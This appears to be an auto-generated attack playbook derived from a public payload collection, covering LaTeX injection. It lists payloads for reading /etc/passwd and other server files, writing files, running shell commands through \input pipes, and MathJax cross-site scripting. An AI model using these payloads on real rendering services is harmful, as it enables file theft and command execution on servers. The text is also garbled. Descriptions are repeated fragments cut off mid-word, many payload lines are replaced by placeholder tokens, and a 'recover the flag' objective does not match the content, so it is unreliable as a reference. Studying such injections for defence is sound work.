# LaTeX Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01955F889FA2CD7A`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: LaTeX Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/LaTeX%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

File Manipulation Read File Write File Command Execution Cross Site Scripting Labs References

## Concept

File Manipulation Read File Write File Command Execution Cross Site Scripting Labs References

## Objective

Reproduce the documented solution for LaTeX Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Read File
- Read File (command 2)
- Read File (command 3)
- Write File

## Tools

file

## Phases

### analysis: Read File

Attackers can read the content of sensitive files on the server. Read file and interpret the LaTeX code in it: Read single lined file: Read multiple lined file: Read text file, without interpreting the content, it will only paste raw file content: If injection point is past document header (\usepackage cannot be used), some control characters can be deactivated in order to use \input on file containing $, #, _, &, null bytes, ... (eg. perl scripts). To bypass a blacklist try to replace one chara

Documented artifact:
\<REDACTED_FLAG>
\<REDACTED_FLAG> # load .tex file (somefile.tex)

### analysis: Read File (command 2)

Attackers can read the content of sensitive files on the server. Read file and interpret the LaTeX code in it: Read single lined file: Read multiple lined file: Read text file, without interpreting the content, it will only paste raw file content: If injection point is past document header (\usepackage cannot be used), some control characters can be deactivated in order to use \input on file containing $, #, _, &, null bytes, ... (eg. perl scripts). To bypass a blacklist try to replace one chara

Documented artifact:
\newread\file
\openin\file=/etc/issue
\read\file to\line
\<REDACTED_FLAG>
\closein\file

### analysis: Read File (command 3)

Attackers can read the content of sensitive files on the server. Read file and interpret the LaTeX code in it: Read single lined file: Read multiple lined file: Read text file, without interpreting the content, it will only paste raw file content: If injection point is past document header (\usepackage cannot be used), some control characters can be deactivated in order to use \input on file containing $, #, _, &, null bytes, ... (eg. perl scripts). To bypass a blacklist try to replace one chara

Documented artifact:
\<REDACTED_FLAG>
\newread\file
\openin\file=/etc/passwd
\loop\unless\ifeof\file
    \read\file to\fileline
    \<REDACTED_FLAG>
\repeat
\closein\file

### analysis: Write File

Write single lined file:

Documented artifact:
\newwrite\outfile
\openout\outfile=cmd.tex
\write\<REDACTED_FLAG>
\write\<REDACTED_FLAG>
\write\<REDACTED_FLAG>
\closeout\outfile

### analysis: Command Execution

The output of the command will be redirected to stdout, therefore you need to use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters (or use \verbatiminput):

Documented artifact:
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>

**Expected:** output of the command will be redirected to stdout, therefore you need to use a temp file to get it.

### analysis: Command Execution (command 2)

The output of the command will be redirected to stdout, therefore you need to use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters (or use \verbatiminput):

Documented artifact:
\immediate\<REDACTED_FLAG>
\<REDACTED_FLAG>

**Expected:** output of the command will be redirected to stdout, therefore you need to use a temp file to get it.

### analysis: Command Execution (command 3)

The output of the command will be redirected to stdout, therefore you need to use a temp file to get it. If you get any LaTex error, consider using base64 to get the result without bad characters (or use \verbatiminput):

Documented artifact:
\input|ls|base64
\input{|"/bin/hostname"}

**Expected:** output of the command will be redirected to stdout, therefore you need to use a temp file to get it.

### analysis: Cross Site Scripting

From @EdOverflow In mathjax

Documented artifact:
\<REDACTED_FLAG>
\<REDACTED_FLAG>{placeholder}

### analysis: Cross Site Scripting (command 2)

From @EdOverflow In mathjax

Documented artifact:
\unicode{">}

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `LaTeX Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/LaTeX%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
